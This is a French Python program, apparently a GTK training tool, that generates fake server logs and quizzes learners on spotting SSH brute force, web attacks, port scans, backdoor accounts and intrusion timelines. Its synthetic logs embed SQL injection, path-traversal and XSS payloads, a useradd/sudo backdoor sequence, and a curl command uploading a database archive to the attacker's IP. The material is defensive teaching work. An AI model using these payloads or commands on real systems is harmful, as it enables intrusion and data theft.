#!/usr/bin/env python3
"""🔍 Atelier logs / SOC : apprendre à lire des journaux et repérer les attaques (fenêtre GTK3, 100 % sur le PC)
   Logs.py            → ouvre l'atelier
   Logs.py examen     → ouvre directement le mode examen (10 questions chronométrées)
Les journaux sont FABRIQUÉS par le programme à chaque exercice (rien n'est lu sur ton système, aucune attaque réelle) :
force brute SSH, requêtes web piégées (SQL, ../, XSS, scanners), blocages du pare-feu, création d'un compte pirate, chronologie d'une intrusion.
Comme le programme connaît l'attaque cachée dedans, il corrige tout seul. Les questions de cours (réflexes de SOC) sont fixes.
Ta progression : ~/.local/share/atelier-code/logs.json · « Expliquer avec mon IA locale » : ton Ollama, comme l'Atelier de code."""
import os, sys, re, json, time, random, threading, subprocess, importlib.util

ICI = os.path.dirname(os.path.abspath(__file__))
MEM_DIR = os.path.expanduser("~/.local/share/atelier-code")
MEM = os.path.join(MEM_DIR, "logs.json")
THEMES = ["SSH : auth.log", "Serveur web : access.log", "Pare-feu : blocages", "Comptes et sudo",
          "Chronologie d'une attaque", "Réflexes de SOC"]
NB_EXAMEN = 10


def norm(s):
    return re.sub(r"\s+", "", str(s).lower()).lstrip("/")


def verifier(q, rep):
    """vrai si la réponse est bonne (espaces et majuscules ignorés)"""
    r = norm(rep)
    return bool(r) and any(r == norm(a) for a in q["answers"])


def Q(theme, prompt, answers, explain, hint, type_="text", options=None, bloc=None, placeholder=""):
    q = {"theme": theme, "prompt": prompt, "type": type_, "answers": list(answers) if isinstance(answers, (list, tuple)) else [str(answers)],
         "explain": explain, "hint": hint, "placeholder": placeholder}
    if options: q["options"] = options
    if bloc: q["bloc"] = bloc
    return q


def choix(theme, prompt, bonne, mauvaises, explain, hint, rng, bloc=None):
    opts = [bonne] + [m for m in dict.fromkeys(mauvaises) if m != bonne][:3]
    rng.shuffle(opts)
    return Q(theme, prompt, [bonne], explain, hint, "choice", opts, bloc)


# ═══════════════════════════ décor commun : fausses machines, fausses adresses ═══════════════════════════
HOTES = ["srv-web", "srv-app", "bastion", "srv-db", "vpn-gw"]
USERS_ATT = ["admin", "root", "test", "oracle", "ubuntu", "postgres", "guest", "pi", "ftpuser", "git", "mysql", "support"]
UA_OK = ["Mozilla/5.0 (X11; Linux x86_64; rv:118.0) Gecko/20100101 Firefox/118.0",
         "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/118.0 Safari/537.36",
         "Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 Safari/604.1"]


def ip_pub(rng):
    return f"{rng.choice([45, 62, 89, 91, 103, 141, 164, 185, 194, 203, 212])}.{rng.randint(1, 254)}.{rng.randint(1, 254)}.{rng.randint(2, 253)}"


def ip_int(rng):
    return rng.choice([f"10.0.0.{rng.randint(10, 60)}", f"192.168.1.{rng.randint(10, 60)}"])


def hms(s):
    s = int(s) % 86400
    return f"{s // 3600:02d}:{s // 60 % 60:02d}:{s % 60:02d}"


def sys_ts(jour, t):
    return f"Oct {jour:2d} {hms(t)}"


def alea(rng, n=10):
    return "".join(rng.choice("abcdefghijklmnopqrstuvwxyz0123456789") for _ in range(n))


def trier(ev):
    """ev = liste de (secondes, texte) → textes dans l'ordre du temps"""
    return [t for _, t in sorted(ev, key=lambda e: e[0])]


# ═══════════════════════════ 1. SSH : auth.log ═══════════════════════════
def _ssh(rng):
    hote, jour, att = rng.choice(HOTES), rng.randint(1, 28), ip_pub(rng)
    t0 = rng.randint(3600, 22 * 3600)
    nf = rng.randint(6, 11); succes = rng.random() < 0.5
    cible = rng.choice(["backup", "deploy", "dev", "marc"])
    users = rng.sample(USERS_ATT, 4)
    ev = []; t = t0; pid = rng.randint(2000, 30000); tsucc = None
    for i in range(nf):
        t += rng.randint(1, 3); pid += rng.randint(1, 4); p = rng.randint(30000, 60000)
        if succes and i >= nf - 3: msg = f"Failed password for {cible} from {att} port {p} ssh2"
        else:
            u = users[i % len(users)]
            msg = f"Failed password for root from {att} port {p} ssh2" if u == "root" else f"Failed password for invalid user {u} from {att} port {p} ssh2"
        ev.append((t, f"{sys_ts(jour, t)} {hote} sshd[{pid}]: {msg}"))
        if rng.random() < 0.3:
            ev.append((t + 0.5, f"{sys_ts(jour, t)} {hote} sshd[{pid}]: Connection closed by {att} port {p} [preauth]"))
    if succes:
        t += 2; pid += 2; p = rng.randint(30000, 60000); tsucc = t
        ev.append((t, f"{sys_ts(jour, t)} {hote} sshd[{pid}]: Accepted password for {cible} from {att} port {p} ssh2"))
        ev.append((t + 0.2, f"{sys_ts(jour, t)} {hote} sshd[{pid}]: pam_unix(sshd:session): session opened for user {cible}(uid=1001) by (uid=0)"))
    for _ in range(rng.randint(2, 3)):
        tl = t0 + rng.randint(-3000, 3000); ipl = ip_int(rng); u = rng.choice(["alice", "bob", "carole"])
        ev.append((tl, f"{sys_ts(jour, tl)} {hote} sshd[{rng.randint(2000, 30000)}]: Accepted publickey for {u} from {ipl} port {rng.randint(30000, 60000)} ssh2: ED25519 SHA256:{alea(rng)}"))
    tl = t0 + rng.randint(-2000, 2000)
    ev.append((tl, f"{sys_ts(jour, tl)} {hote} sshd[{rng.randint(2000, 30000)}]: Failed password for alice from {ip_int(rng)} port {rng.randint(30000, 60000)} ssh2"))
    return {"lignes": trier(ev), "att": att, "nfail": nf, "succes": succes, "cible": cible, "tsucc": tsucc and hms(tsucc)}


def g_ssh(rng):
    T = THEMES[0]; d = _ssh(rng); bloc = "\n".join(d["lignes"]); att = d["att"]
    k = rng.choice(["ip", "nfail", "type", "entre"] + (["heure", "compte"] if d["succes"] else []))
    if k == "ip":
        return Q(T, "Quelle adresse IP mène une attaque contre ce serveur ?", [att],
                 f"{att} enchaîne les « Failed password » à quelques secondes d'intervalle, avec des comptes différents : c'est une force brute. Les IP en 10.x ou 192.168.x sont internes.",
                 "Cherche l'IP qui revient dans plein de « Failed password » très rapprochés (pas celle d'une personne qui s'est trompée une fois).", bloc=bloc, placeholder="ex : 185.12.3.4")
    if k == "nfail":
        return Q(T, f"Combien de lignes « Failed password » viennent de {att} ?", [str(d["nfail"])],
                 f"On compte seulement les lignes « Failed password … from {att} » : {d['nfail']}. Ne compte pas les « Connection closed », ni l'échec d'une autre IP.",
                 "Sur un vrai serveur : grep 'Failed password' auth.log | grep IP | wc -l", bloc=bloc, placeholder="un nombre")
    if k == "type":
        return choix(T, "Quel type d'attaque voit-on dans ce journal ?", "Force brute sur SSH", ["Injection SQL", "Scan de ports", "Déni de service (DDoS)"],
                     "Beaucoup d'essais de mots de passe sur plusieurs comptes (admin, root, test…) depuis une même IP = force brute sur SSH.",
                     "Regarde ce qui se répète : des mots de passe refusés pour des noms d'utilisateurs différents.", rng, bloc)
    if k == "entre":
        autres = ["root", "admin", "alice", "marc", "deploy", "dev", "backup"]
        if d["succes"]:
            return choix(T, f"{att} est-elle entrée sur le serveur ?", f"Oui, avec le compte « {d['cible']} »",
                         [f"Oui, avec le compte « {a} »" for a in autres if a != d["cible"]][:2] + ["Non, tous ses essais ont échoué"],
                         f"Une ligne « Accepted password for {d['cible']} from {att} » apparaît après les échecs : le mot de passe de ce compte a été deviné.",
                         "Cherche « Accepted » avec l'IP de l'attaquant.", rng, bloc)
        return choix(T, f"{att} est-elle entrée sur le serveur ?", "Non, tous ses essais ont échoué", [f"Oui, avec le compte « {a} »" for a in ["root", "admin", "backup"]],
                     f"Aucune ligne « Accepted … from {att} » : les essais ont tous échoué. Les « Accepted publickey » viennent d'IP internes.",
                     "Cherche « Accepted » avec l'IP de l'attaquant.", rng, bloc)
    if k == "heure":
        return Q(T, f"À quelle heure {att} a-t-elle réussi à se connecter ? (hh:mm:ss)", [d["tsucc"]],
                 f"La ligne « Accepted password … from {att} » est horodatée {d['tsucc']}.", "Prends l'heure de la ligne « Accepted password » de l'attaquant.", bloc=bloc, placeholder="hh:mm:ss")
    return Q(T, f"Quel compte a été piraté par {att} ?", [d["cible"]],
             f"Les derniers échecs visent « {d['cible']} », puis « Accepted password for {d['cible']} » : c'est ce compte qui a cédé.", "Le compte de la ligne « Accepted password » venant de l'attaquant.", bloc=bloc, placeholder="nom du compte")


# ═══════════════════════════ 2. serveur web : access.log ═══════════════════════════
PAGES = ["/", "/index.html", "/about", "/contact", "/products?id=12", "/blog/post-3", "/css/site.css", "/js/app.js", "/images/logo.png", "/login"]
SCANNERS = [("Nikto/2.1.6", "Nikto"), ("sqlmap/1.7.8#stable (https://sqlmap.org)", "sqlmap"),
            ("Mozilla/5.0 (compatible; Nmap Scripting Engine; https://nmap.org/book/nse.html)", "Nmap"), ("gobuster/3.6", "gobuster")]
SCAN_PATHS = ["/admin", "/wp-login.php", "/phpmyadmin/", "/.env", "/.git/config", "/backup.zip", "/server-status", "/config.php", "/administrator/", "/db.sql"]
PAYLOADS = {
    "Injection SQL": ["/products?id=1'%20OR%20'1'='1", "/products?id=1%20UNION%20SELECT%20username,password%20FROM%20users--", "/login?user=admin'--", "/products?id=1;%20DROP%20TABLE%20users"],
    "Traversée de répertoire": ["/download?file=../../../../etc/passwd", "/view?page=..%2f..%2f..%2fetc%2fpasswd", "/static/../../../../etc/shadow"],
    "XSS": ["/search?q=%3Cscript%3Ealert(1)%3C/script%3E", "/comment?msg=%3Cimg%20src=x%20onerror=alert(document.cookie)%3E"],
}
TYPES_WEB = ["Injection SQL", "Traversée de répertoire", "XSS", "Scan de vulnérabilités"]
EXPL_WEB = {
    "Injection SQL": "Des morceaux de SQL (OR '1'='1, UNION SELECT, --, DROP TABLE) dans l'URL : on essaie de tromper la base de données.",
    "Traversée de répertoire": "« ../ » (ou ..%2f) pour remonter dans les dossiers et lire /etc/passwd : c'est du path traversal.",
    "XSS": "%3Cscript%3E = <script> : on essaie d'injecter du JavaScript dans la page (XSS).",
    "Scan de vulnérabilités": "Beaucoup de chemins sensibles testés en rafale (/admin, /.env, /.git…) avec surtout des 404, et un outil automatique dans le User-Agent.",
}


def _web(rng):
    jour, att, t0 = rng.randint(1, 28), ip_pub(rng), rng.randint(3600, 22 * 3600)
    typ = rng.choice(TYPES_WEB); ev = []; ua_att = rng.choice(UA_OK); outil = None; atq = []
    def taille(s): return {200: rng.randint(300, 5000), 404: rng.randint(150, 400), 403: rng.randint(190, 300), 500: rng.randint(0, 300), 304: 0}[s]
    def ligne(ip, t, chemin, statut, ua):
        return f'{ip} - - [{jour:02d}/Oct/2026:{hms(t)} +0000] "GET {chemin} HTTP/1.1" {statut} {taille(statut)} "-" "{ua}"'
    t = t0
    if typ == "Scan de vulnérabilités":
        ua_att, outil = rng.choice(SCANNERS)
        chemins = rng.sample(SCAN_PATHS, rng.randint(6, 9))
        for i, c in enumerate(chemins):
            t += rng.randint(0, 2); s = 404 if i == 0 else rng.choices([404, 403, 200], [8, 2, 1])[0]
            atq.append((t, c, s))
    else:
        t += 1; atq.append((t, "/", 200))
        for c in rng.sample(PAYLOADS[typ], min(rng.randint(2, 4), len(PAYLOADS[typ]))):
            t += rng.randint(2, 20); atq.append((t, c, rng.choice([200, 200, 500, 403, 404])))
    for tt, c, s in atq: ev.append((tt, ligne(att, tt, c, s, ua_att)))
    for _ in range(rng.randint(8, 10)):
        tt = t0 + rng.randint(-1500, 1500); ev.append((tt, ligne(ip_pub(rng), tt, rng.choice(PAGES), rng.choice([200, 200, 200, 304]), rng.choice(UA_OK))))
    n404 = sum(1 for _, _, s in atq if s == 404)
    reussi = any(s == 200 for _, c, s in atq if c != "/")
    return {"lignes": trier(ev), "att": att, "typ": typ, "outil": outil, "n404": n404, "reussi": reussi}


def g_web(rng):
    T = THEMES[1]; d = _web(rng); bloc = "\n".join(d["lignes"]); att = d["att"]; scan = d["typ"] == "Scan de vulnérabilités"
    k = rng.choice(["ip", "type", "type"] + (["outil", "n404"] if scan else ["reussi"]))
    if k == "ip":
        return Q(T, "Quelle adresse IP envoie les requêtes suspectes ?", [att],
                 f"{att} est la seule IP dont les requêtes contiennent des chemins ou des morceaux de code anormaux. Les autres lignes sont des visites normales.",
                 "Repère l'URL qui ne ressemble pas à une vraie page (../, SELECT, <script>, /.env…) puis lis l'IP au début de la ligne.", bloc=bloc, placeholder="ex : 185.12.3.4")
    if k == "type":
        return choix(T, "Quel type d'attaque ou d'activité voit-on dans ce journal ?", d["typ"], [x for x in TYPES_WEB if x != d["typ"]],
                     EXPL_WEB[d["typ"]], "Regarde les URL demandées par l'IP suspecte : que contiennent-elles ?", rng, bloc)
    if k == "outil":
        return choix(T, "Quel outil automatique trahit le User-Agent de l'attaquant ?", d["outil"], [o for _, o in SCANNERS if o != d["outil"]],
                     f"Le User-Agent (dernier champ entre guillemets) annonce « {d['outil']} » : un humain avec un navigateur n'écrit jamais ça.", "Lis le dernier champ entre guillemets des lignes suspectes.", rng, bloc)
    if k == "n404":
        return Q(T, f"Combien de requêtes de {att} ont reçu une erreur 404 (introuvable) ?", [str(d["n404"])],
                 f"Il y a {d['n404']} lignes de {att} avec le code 404 : l'outil teste des chemins qui n'existent pas.", "Après la requête entre guillemets, le nombre à 3 chiffres est le code HTTP.", bloc=bloc, placeholder="un nombre")
    if d["reussi"]:
        return choix(T, "L'attaque semble-t-elle avoir fonctionné ?", "Peut-être : le serveur a répondu 200 à une requête piégée",
                     ["Non : toutes les requêtes ont été refusées (403/404)", "Non : le serveur est éteint", "Oui : on voit le mot de passe dans le log"],
                     "Un code 200 sur une requête piégée veut dire « le serveur a répondu normalement » : il faut vérifier la réponse de plus près. 403 = interdit, 404 = introuvable.",
                     "200 = OK, 403 = interdit, 404 = introuvable, 500 = erreur serveur.", rng, bloc)
    return choix(T, "L'attaque semble-t-elle avoir fonctionné ?", "Non : le serveur a refusé ou ne trouve rien (403/404/500)",
                 ["Oui : le serveur a répondu 200 à une requête piégée", "Oui : on voit le mot de passe dans le log", "On ne peut rien savoir"],
                 "Les requêtes piégées reçoivent 403, 404 ou 500 : refusées ou sans effet visible. 200 aurait été plus inquiétant.",
                 "200 = OK, 403 = interdit, 404 = introuvable, 500 = erreur serveur.", rng, bloc)


# ═══════════════════════════ 3. pare-feu : blocages ═══════════════════════════
SERV = {21: "FTP", 22: "SSH", 23: "Telnet", 25: "SMTP", 80: "HTTP", 110: "POP3", 139: "NetBIOS", 443: "HTTPS", 445: "SMB",
        1433: "MS-SQL", 3306: "MySQL", 3389: "RDP", 5900: "VNC", 8080: "HTTP alternatif"}


def _pf(rng):
    hote, jour, att, dst = rng.choice(HOTES), rng.randint(1, 28), ip_pub(rng), "10.0.0.5"
    scenario = rng.choice(["scan", "brute"]); t0 = rng.randint(3600, 22 * 3600); ev = []; t = t0
    def ligne(tt, ip, spt, dpt):
        return f"{sys_ts(jour, tt)} {hote} kernel: [UFW BLOCK] IN=eth0 SRC={ip} DST={dst} PROTO=TCP SPT={spt} DPT={dpt}"
    if scenario == "scan":
        ports = rng.sample(sorted(SERV), rng.randint(6, 10)); port = None
        for p in ports: t += rng.randint(0, 1); ev.append((t, ligne(t, att, rng.randint(40000, 60000), p)))
    else:
        port = rng.choice([22, 3389, 21, 3306, 5900]); ports = [port]
        for _ in range(rng.randint(7, 11)): t += rng.randint(2, 4); ev.append((t, ligne(t, att, rng.randint(40000, 60000), port)))
    for _ in range(rng.randint(3, 4)):
        tt = t0 + rng.randint(-1200, 1200); ev.append((tt, ligne(tt, ip_pub(rng), rng.randint(40000, 60000), rng.choice([23, 445, 5060, 1433, 8080]))))
    return {"lignes": trier(ev), "att": att, "scenario": scenario, "ports": ports, "port": port}


def g_pf(rng):
    T = THEMES[2]; d = _pf(rng); bloc = "\n".join(d["lignes"]); att = d["att"]
    k = rng.choice(["ip", "type", "type"] + (["nports"] if d["scenario"] == "scan" else ["service"]))
    if k == "ip":
        return Q(T, "Quelle adresse IP est la plus active dans ces blocages ?", [att],
                 f"{att} revient presque sur toutes les lignes. Les autres IP n'apparaissent qu'une fois : du bruit d'Internet.", "Compte quelle SRC= revient le plus souvent.", bloc=bloc, placeholder="ex : 185.12.3.4")
    if k == "type":
        if d["scenario"] == "scan":
            return choix(T, f"Que fait {att} ?", "Un scan de ports (reconnaissance)", ["Une force brute sur un seul service", "Une attaque par déni de service", "Une simple erreur de configuration"],
                         "Beaucoup de ports de destination (DPT) différents en quelques secondes : l'IP cherche quels services sont ouverts. C'est la première étape d'une attaque.",
                         "Regarde les DPT= : sont-ils tous pareils, ou tous différents ?", rng, bloc)
        return choix(T, f"Que fait {att} ?", "Une force brute sur un seul service (même port, répété)", ["Un scan de ports (reconnaissance)", "Une attaque par déni de service", "Une simple erreur de configuration"],
                     f"Toujours le même port ({d['port']}) visé, encore et encore, quelques secondes d'écart : on insiste sur un service pour deviner un mot de passe.",
                     "Regarde les DPT= : sont-ils tous pareils, ou tous différents ?", rng, bloc)
    if k == "nports":
        return Q(T, f"Combien de ports différents {att} a-t-elle visés ?", [str(len(d["ports"]))],
                 f"On compte les DPT distincts des lignes SRC={att} : {len(d['ports'])}.", "Ne compte que les lignes de cette IP et chaque port une seule fois.", bloc=bloc, placeholder="un nombre")
    bonne = f"{SERV[d['port']]} (port {d['port']})"
    return choix(T, f"Quel service {att} essaie-t-elle de forcer ?", bonne, [f"{SERV[p]} (port {p})" for p in rng.sample([x for x in SERV if x != d["port"]], 3)],
                 f"Le port {d['port']} est celui de {SERV[d['port']]}. Il faut connaître les ports courants : 22 SSH, 3389 RDP, 21 FTP, 3306 MySQL, 5900 VNC.",
                 "Regarde le DPT= qui se répète et pense à la liste des ports connus.", rng, bloc)


# ═══════════════════════════ 4. comptes et sudo ═══════════════════════════
CMD_OK = ["/usr/bin/apt update", "/bin/systemctl restart nginx", "/usr/bin/tail -n 50 /var/log/syslog", "/bin/ls /var/log"]
NOMS_PIRATE = ["sysupdate", "support", "nagios2", "backupadm", "svc_web"]


def _sudo(rng):
    hote, jour = rng.choice(HOTES), rng.randint(1, 28)
    legits = rng.sample(["alice", "bob", "carole", "marc", "sophie"], 3); susp, o1, o2 = legits
    nouveau = rng.choice(NOMS_PIRATE); t0 = rng.randint(3600, 22 * 3600); ev = []
    def sudo(tt, u, cmd, n=1): return f"{sys_ts(jour, tt)} {hote} sudo:    {u} : TTY=pts/{n} ; PWD=/home/{u} ; USER=root ; COMMAND={cmd}"
    def echec(tt, u, n=1): return f"{sys_ts(jour, tt)} {hote} sudo: pam_unix(sudo:auth): authentication failure; logname={u} uid=1001 euid=0 tty=/dev/pts/{n} ruser={u} rhost=  user={u}"
    for u in (o1, o2, o1):
        tt = t0 + rng.randint(-3000, 3000); ev.append((tt, sudo(tt, u, rng.choice(CMD_OK), 0)))
    tt = t0 + rng.randint(-3000, 3000); ev.append((tt, echec(tt, o2, 0)))
    nf = rng.randint(2, 4); t = t0
    for _ in range(nf): t += rng.randint(3, 8); ev.append((t, echec(t, susp)))
    cmd = f"/usr/sbin/useradd -m -s /bin/bash {nouveau}"
    t += 6; ev.append((t, sudo(t, susp, cmd))); ev.append((t + 0.1, f"{sys_ts(jour, t)} {hote} useradd[{rng.randint(2000, 9000)}]: new user: name={nouveau}, UID=1005, GID=1005, home=/home/{nouveau}, shell=/bin/bash"))
    t += 9; ev.append((t, sudo(t, susp, f"/usr/sbin/usermod -aG sudo {nouveau}")))
    ev.append((t + 0.1, f"{sys_ts(jour, t)} {hote} usermod[{rng.randint(2000, 9000)}]: add '{nouveau}' to group 'sudo'"))
    return {"lignes": trier(ev), "susp": susp, "nouveau": nouveau, "nf": nf, "cmd": cmd, "autres": [o1, o2]}


def g_sudo(rng):
    T = THEMES[3]; d = _sudo(rng); bloc = "\n".join(d["lignes"])
    k = rng.choice(["nouveau", "qui", "cmd", "nf", "groupe"])
    if k == "nouveau":
        return choix(T, "Quel compte suspect a été créé sur la machine ?", d["nouveau"], [n for n in NOMS_PIRATE if n != d["nouveau"]],
                     f"« useradd … name={d['nouveau']} » : un nouveau compte apparaît, puis il reçoit le groupe sudo : c'est une porte dérobée (persistance).", "Cherche les lignes useradd.", rng, bloc)
    if k == "qui":
        return Q(T, "Quel utilisateur a créé ce compte avec sudo ?", [d["susp"]],
                 f"La ligne sudo avec COMMAND=/usr/sbin/useradd est celle de {d['susp']}. C'est aussi lui qui avait enchaîné les échecs d'authentification juste avant.",
                 "Regarde le nom au début de la ligne sudo qui lance useradd.", bloc=bloc, placeholder="nom d'utilisateur")
    if k == "cmd":
        return choix(T, "Quelle commande sudo est la plus suspecte ?", d["cmd"], CMD_OK,
                     "Créer un utilisateur avec un shell n'a rien à voir avec une maintenance normale (apt update, redémarrer nginx, lire des logs).", "Quelle commande ne ressemble pas à de la maintenance ?", rng, bloc)
    if k == "nf":
        return Q(T, f"Combien d'échecs d'authentification sudo pour {d['susp']} ?", [str(d["nf"])],
                 f"On compte les lignes « authentication failure … user={d['susp']} » : {d['nf']}. L'échec d'un autre utilisateur ne compte pas.", "Compte seulement les lignes de cet utilisateur (user=...).", bloc=bloc, placeholder="un nombre")
    return choix(T, "Quel groupe donne les droits d'administrateur au nouveau compte ?", "sudo", ["users", "www-data", "staff"],
                 "« usermod -aG sudo » ajoute le compte au groupe sudo : il peut désormais tout faire en root.", "Regarde la ligne usermod.", rng, bloc)


# ═══════════════════════════ 5. chronologie d'une attaque ═══════════════════════════
PHASES = ["Reconnaissance", "Accès initial", "Élévation de privilèges", "Persistance", "Exfiltration"]
NORMAL = "Activité normale"


def _chrono(rng):
    hote, jour, att = rng.choice(HOTES), rng.randint(1, 28), ip_pub(rng)
    cible = rng.choice(["backup", "deploy", "dev"]); nouveau = rng.choice(NOMS_PIRATE)
    t = rng.randint(3600, 20 * 3600); m = rng.randint(3, 12); ev = []
    def add(tt, phase, texte): ev.append((tt, (phase, f"{sys_ts(jour, tt)} {hote} {texte}")))
    for p in rng.sample([22, 80, 443, 3306, 3389], 2):
        t += 1; add(t, "Reconnaissance", f"kernel: [UFW BLOCK] IN=eth0 SRC={att} DST=10.0.0.5 PROTO=TCP SPT={rng.randint(40000, 60000)} DPT={p}")
    t += 70; add(t, "Accès initial", f"sshd[{rng.randint(2000, 9000)}]: Failed password for {cible} from {att} port {rng.randint(30000, 60000)} ssh2")
    t += 4; ta = t; add(t, "Accès initial", f"sshd[{rng.randint(2000, 9000)}]: Accepted password for {cible} from {att} port {rng.randint(30000, 60000)} ssh2")
    add(ta + 20, "Élévation de privilèges", f"sudo:    {cible} : TTY=pts/0 ; PWD=/home/{cible} ; USER=root ; COMMAND=/bin/bash")
    tp = ta + 60 * m; add(tp, "Persistance", f"useradd[{rng.randint(2000, 9000)}]: new user: name={nouveau}, UID=1005, GID=1005, home=/home/{nouveau}, shell=/bin/bash")
    add(tp + 90, "Exfiltration", f"sudo:    {cible} : TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND=/usr/bin/curl -T /tmp/db.tgz http://{att}/up")
    tn = ta - rng.randint(300, 2000); add(tn, NORMAL, f"sshd[{rng.randint(2000, 9000)}]: Accepted publickey for alice from {ip_int(rng)} port {rng.randint(30000, 60000)} ssh2: ED25519 SHA256:{alea(rng)}")
    tn = ta + rng.randint(200, 400); add(tn, NORMAL, f"CRON[{rng.randint(2000, 9000)}]: pam_unix(cron:session): session opened for user root(uid=0) by (uid=0)")
    ev.sort(key=lambda e: e[0])
    return {"phases": [e[1][0] for e in ev], "lignes": [e[1][1] for e in ev], "ta": hms(ta), "minutes": m}


def g_chrono(rng):
    T = THEMES[4]; d = _chrono(rng); n = len(d["lignes"])
    bloc = "\n".join(f"{i + 1:>2} │ {l}" for i, l in enumerate(d["lignes"]))
    uniques = [p for p in PHASES[2:] if d["phases"].count(p) == 1]
    k = rng.choice(["phase", "phase", "ligne", "heure", "minutes"])
    if k == "phase":
        i = rng.randrange(n); bonne = d["phases"][i]
        ex = {"Reconnaissance": "Des connexions bloquées sur plusieurs ports : l'attaquant regarde ce qui est ouvert.",
              "Accès initial": "Il essaie des mots de passe puis réussit à entrer (Accepted).",
              "Élévation de privilèges": "Il lance un shell en root avec sudo pour avoir tous les droits.",
              "Persistance": "Il crée un nouveau compte pour pouvoir revenir plus tard.",
              "Exfiltration": "Il envoie un fichier de données vers son propre serveur.",
              NORMAL: "Une connexion avec clé depuis une IP interne, ou une tâche cron : rien d'anormal."}[bonne]
        return choix(T, f"À quelle phase de l'attaque appartient la ligne {i + 1} ?", bonne, [p for p in PHASES + [NORMAL] if p != bonne], ex,
                     "Pense à l'ordre d'une intrusion : on regarde, on entre, on monte en droits, on s'installe, on emporte.", rng, bloc)
    if k == "ligne":
        p = rng.choice(uniques); i = d["phases"].index(p) + 1
        return choix(T, f"Quelle ligne correspond à la phase « {p} » ?", f"Ligne {i}", [f"Ligne {j}" for j in rng.sample([x for x in range(1, n + 1) if x != i], 3)],
                     {"Élévation de privilèges": "sudo … COMMAND=/bin/bash : un shell root.", "Persistance": "useradd : un compte créé pour revenir plus tard.",
                      "Exfiltration": "curl -T envoie un fichier vers l'IP de l'attaquant."}[p], "Quelle commande ou quel événement correspond à cette étape ?", rng, bloc)
    if k == "heure":
        return Q(T, "À quelle heure l'attaquant est-il entré sur le serveur ? (hh:mm:ss)", [d["ta"]], f"Entrer = la ligne « Accepted password » de l'IP attaquante : {d['ta']}.", "Cherche « Accepted password » (pas « Accepted publickey » d'une IP interne).", bloc=bloc, placeholder="hh:mm:ss")
    return Q(T, "Combien de minutes entre son entrée sur le serveur et la création du compte ?", [str(d["minutes"])],
             f"Entrée à {d['ta']}, création du compte {d['minutes']} minutes plus tard (même seconde).", "Soustrais l'heure de « Accepted password » à celle de « useradd ».", bloc=bloc, placeholder="un nombre de minutes")


# ═══════════════════════════ 6. réflexes de SOC ═══════════════════════════
SOC = [
    ("Quel fichier contient les journaux d'authentification sur Debian / Ubuntu / Pop!_OS ?", "/var/log/auth.log", ["/var/log/boot.log", "/var/log/dmesg", "/etc/passwd"], "auth.log : connexions SSH, sudo, création de comptes (sur Red Hat c'est /var/log/secure)."),
    ("Quel fichier contient les journaux d'authentification sur Red Hat / CentOS / Fedora ?", "/var/log/secure", ["/var/log/auth.log", "/var/log/messages", "/etc/shadow"], "Sur la famille Red Hat, c'est /var/log/secure."),
    ("Quelle commande suit un journal en direct, au fur et à mesure ?", "tail -f", ["head -n 1", "cat -n", "wc -l"], "tail -f fichier affiche les nouvelles lignes dès qu'elles arrivent."),
    ("Quelle commande compte le nombre de lignes reçues ?", "wc -l", ["tail -f", "sort -u", "cut -d"], "grep … | wc -l : on compte les lignes qui correspondent."),
    ("Quelle commande lit les journaux de systemd, par exemple ceux du service ssh ?", "journalctl -u ssh", ["tail -f ssh", "cat /etc/ssh", "dmesg ssh"], "journalctl -u nom_du_service affiche son journal ; -f pour suivre en direct."),
    ("Que veut dire « faux positif » ?", "Une alerte déclenchée alors qu'il n'y a pas d'attaque", ["Une attaque qui n'a pas été détectée", "Une attaque bloquée par le pare-feu", "Un mot de passe faux"], "Faux positif : fausse alarme. Faux négatif : attaque ratée par la détection (le plus dangereux)."),
    ("Que veut dire « faux négatif » ?", "Une vraie attaque que la détection n'a pas vue", ["Une alerte inutile", "Un mot de passe refusé", "Un port fermé"], "Faux négatif : l'attaque passe sans alerte. C'est pour ça qu'on ne se repose pas sur un seul outil."),
    ("Qu'est-ce qu'un IOC (indicateur de compromission) ?", "Une trace qui prouve ou laisse penser qu'il y a eu une intrusion (IP, hash, nom de fichier…)", ["Un logiciel antivirus", "Un type de pare-feu", "Un mot de passe fort"], "Exemples : l'IP d'un attaquant, le hash d'un malware, un domaine malveillant."),
    ("À quoi sert un SIEM ?", "Rassembler les journaux de tout le parc et lever des alertes", ["Chiffrer les disques", "Scanner les ports", "Sauvegarder les mots de passe"], "Un SIEM (Wazuh, Splunk, Elastic…) centralise les logs, les corrèle et alerte."),
    ("Quelle est la différence entre un IDS et un IPS ?", "L'IDS détecte et alerte, l'IPS détecte et bloque", ["L'IDS bloque, l'IPS alerte", "Aucune", "L'IDS chiffre, l'IPS compresse"], "IDS = détection (comme une alarme). IPS = prévention (il bloque aussi)."),
    ("À quoi sert fail2ban ?", "Bannir automatiquement les IP qui multiplient les échecs de connexion", ["Chiffrer les logs", "Sauvegarder le serveur", "Mettre à jour le système"], "fail2ban lit les logs (auth.log…) et ajoute une règle de pare-feu contre les IP qui font de la force brute."),
    ("Que signifie le code HTTP 403 ?", "Accès interdit", ["Page introuvable", "Erreur du serveur", "Tout va bien"], "403 = interdit, 404 = introuvable, 200 = OK, 500 = erreur du serveur, 401 = authentification requise."),
    ("Que signifie le code HTTP 404 ?", "Page introuvable", ["Accès interdit", "Erreur du serveur", "Redirection"], "Beaucoup de 404 d'une même IP en peu de temps = un scanner qui teste des chemins."),
    ("Quelle différence entre force brute et « credential stuffing » ?", "Force brute : on devine ; credential stuffing : on réutilise des identifiants déjà fuités", ["Aucune", "La force brute vise le web, l'autre le Wi-Fi", "Credential stuffing est une attaque DDoS"], "Credential stuffing : les couples email/mot de passe volés ailleurs sont testés sur d'autres sites."),
    ("Pourquoi les machines doivent-elles avoir la même heure (NTP) ?", "Pour pouvoir remettre les événements de plusieurs machines dans le bon ordre", ["Pour économiser la batterie", "Pour chiffrer les logs", "Pour accélérer le réseau"], "Une chronologie d'attaque n'a de sens que si toutes les horloges sont synchronisées."),
    ("Que fait-on en premier si l'on suspecte un compte compromis ?", "Isoler / désactiver le compte et conserver les preuves", ["Supprimer tous les logs", "Éteindre le serveur sans rien noter", "Ignorer, ça passera"], "Contenir d'abord, garder les preuves (logs, copies), puis comprendre et nettoyer. Effacer les logs détruit l'enquête."),
